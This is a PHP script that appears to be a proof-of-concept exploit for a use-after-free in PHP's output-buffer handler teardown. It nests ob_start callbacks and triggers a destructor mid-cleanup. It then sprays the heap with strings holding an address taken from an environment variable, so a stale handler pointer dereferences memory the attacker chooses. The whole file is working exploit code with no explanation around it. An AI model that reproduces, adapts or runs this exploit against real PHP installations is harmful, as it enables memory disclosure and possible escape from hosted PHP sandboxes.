<?php
error_reporting(0);
register_shutdown_function(function() { exit(0); });

$addr_str = getenv('READ_TARGET_ADDR');
if ($addr_str === false) exit(1);
$target = intval($addr_str, 16);

class Trigger {
    private int $target;
    public function __construct(int $target) { $this->target = $target; }
    public function __destruct() {
        $target = $this->target;
        for ($i = 0; $i < 13; $i++) {
            ob_start();
        }
        // Spray: place target address at P+24 so stale read dereferences it
        // as a php_output_handler* → dtor reads from target page → page fault
        $addr_bytes = pack("q", $target);
        $pad = str_repeat("\x00", 80);
        $prefix = $addr_bytes; // P+24 = target address (handler ptr)
        $spray = array_fill(0, 500, null);
        for ($i = 0; $i < 500; $i++) {
            $spray[$i] = $prefix . $addr_bytes . $pad;
        }
        $GLOBALS['_spray'] = $spray;
    }
}

for ($i = 0; $i < 3; $i++) {
    ob_start(function($buf) { return $buf; });
}

$trigger = new Trigger($target);
ob_start(function($buf) use ($trigger) {
    return $buf;
});
unset($trigger);

ob_start(function($buf) {
    ob_start(function($b) { return $b; });
    return $buf;
}, 1);

echo "x";
